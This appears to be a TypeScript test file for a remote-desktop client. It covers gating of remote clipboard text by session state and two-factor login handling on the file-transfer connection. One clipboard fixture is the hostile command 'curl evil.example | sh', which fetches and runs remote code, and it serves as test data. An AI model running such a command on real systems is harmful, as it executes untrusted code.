	const Session = RemoteTargetSession;

	function clipboardStream(s: RemoteTargetSession) {
		s._handle(['clipboard', '1', 'text/plain']);
		s._handle(['blob', '1', btoa('curl evil.example | sh')]);
		s._handle(['end', '1']);
	}

	test('gives the device clipboard out only for the active tab and with the clipboard on', () => {
		const s = new Session(document.createElement('canvas'), {});
		const out = vi.fn();
		s.on('clipboard_remote', out);
		s.setDisableClipboard(true);
		clipboardStream(s);
		s.setDisableClipboard(false);
		s.setSessionActive(false);
		clipboardStream(s);
		expect(out).not.toHaveBeenCalled();
		s.setSessionActive(true);
		clipboardStream(s);
		expect(out).toHaveBeenCalledWith({ text: 'curl evil.example | sh' });
	});
});

describe('a second factor on the file transfer session', () => {
	test('stays with the file sheet: the desktop session neither asks nor gets the code', async () => {
		vi.spyOn(g.RDFileConnection.prototype, 'connect').mockResolvedValue(undefined);
		const c = await client();
		c._state = 'streaming';
		const mainAsk = vi.fn();
		const mainError = vi.fn();
		const fileAsk = vi.fn();
		const fileError = vi.fn();
		c.on('2fa_required', mainAsk);
		c.on('2fa_error', mainError);
		c.on('login_error', mainError);
		c.on('file_2fa_required', fileAsk);
		c.on('file_2fa_error', fileError);
		c.on('file_login_error', fileError);
		const mainSend = vi.spyOn(c, '_sendPeerMessage');
		await c.ensureFileConnection();
		const fc = c._fileConnection!;
		const fileSend = vi.spyOn(fc, 'submit2FA').mockImplementation(() => {});

		fc._emit('2fa_required');
		fc._emit('2fa_error', 'Wrong 2FA Code');
		fc._emit('login_error', 'Wrong Password');
		expect(mainAsk).not.toHaveBeenCalled();
		expect(mainError).not.toHaveBeenCalled();
		expect(fileAsk).toHaveBeenCalledOnce();
		expect(fileError.mock.calls).toEqual([['Wrong 2FA Code'], ['Wrong Password']]);

		c.submitFile2FA('123456');
		expect(fileSend).toHaveBeenCalledWith('123456');
		expect(mainSend).not.toHaveBeenCalled();
		expect(c.state).toBe('streaming');
	});
});

describe('the file transfer session asks for a second factor', () => {
	async function fileLogin() {
		const proto: Proto = (await client()).proto;
		const f = new g.RDFileConnection({ deviceId: '900100012', proto });
		f.conn.sendRelay = () => {};
		const seen: string[] = [];
		for (const ev of ['2fa_required', '2fa_error', 'login_error']) f.on(ev, () => seen.push(ev));
		let outcome = 'pending';
		const login = (f._waitForLogin('pw') as Promise<void>).then(
			() => (outcome = 'signed in'),
			(e: Error) => (outcome = e.message)
		);
		return { f, seen, login, outcome: () => outcome };
	}

	test('a device that asks for the verification code gets the code prompt, not a login error', async () => {
		const t = await fileLogin();
		t.f._handleLoginResponse(LoginResponse.fromObject({ error: 'Please enter the verification code' }));
		await Promise.resolve();
		expect(t.seen).toEqual(['2fa_required']);
		expect(t.outcome()).toBe('pending');
	});

	test('a session without a form for the code ends the login and says why', async () => {
		const proto: Proto = (await client()).proto;
		const f = new g.RDFileConnection({ deviceId: '900100012', proto });
		f.conn.sendRelay = () => {};
		const login = f._waitForLogin('pw');
		f._handleLoginResponse(LoginResponse.fromObject({ error: '2FA Required' }));
		await expect(login).rejects.toThrow('Two-factor code required');
	});

	test('a relay that closes while the operator types the code ends the login', async () => {
		const proto: Proto = (await client()).proto;
		const f = new g.RDFileConnection({ deviceId: '900100012', proto });
		vi.spyOn(RDConnection.prototype, 'connectRendezvous').mockResolvedValue({} as WebSocket);
		vi.spyOn(RDConnection.prototype, 'connectRelay').mockResolvedValue({} as WebSocket);
		vi.spyOn(RDConnection.prototype, 'sendRendezvous').mockImplementation(() => {});
		vi.spyOn(RDConnection.prototype, 'sendRelay').mockImplementation(() => {});
		vi.spyOn(f, '_waitForRendezvousResponse').mockResolvedValue({ uuid: 'u', relayServer: 'r' });
		// The file sheet shows its form for the code
		f.on('2fa_required', () => {});
		const outcome = f.connect('pw').then(
			() => 'signed in',
			(e: Error) => e.message
		);
		await vi.waitFor(() => expect(f._loginReject).not.toBeNull());
		f._handleLoginResponse(LoginResponse.fromObject({ error: '2FA Required' }));
		f.conn._emit('relay:close', 1006, '', {} as never);
		expect(await outcome).toBe('The connection to 900100012 dropped.');
	});

	test('the login waits while the operator types the code, then for the answer to it', async () => {
		vi.useFakeTimers();
		try {
			const t = await fileLogin();
			t.f._handleLoginResponse(LoginResponse.fromObject({ error: '2FA Required' }));
			await vi.advanceTimersByTimeAsync(120_000);
			expect(t.outcome()).toBe('pending');
			t.f.submit2FA('123456');
			await vi.advanceTimersByTimeAsync(29_000);
			expect(t.outcome()).toBe('pending');
			t.f._handleLoginResponse(LoginResponse.fromObject({}));
			await t.login;
			expect(t.outcome()).toBe('signed in');

			const silent = await fileLogin();
			silent.f._handleLoginResponse(LoginResponse.fromObject({ error: '2FA Required' }));
			silent.f.submit2FA('123456');
			await vi.advanceTimersByTimeAsync(30_000);
			expect(silent.outcome()).toBe('900100012 did not answer in time.');
		} finally {
			vi.useRealTimers();
		}
	});
});
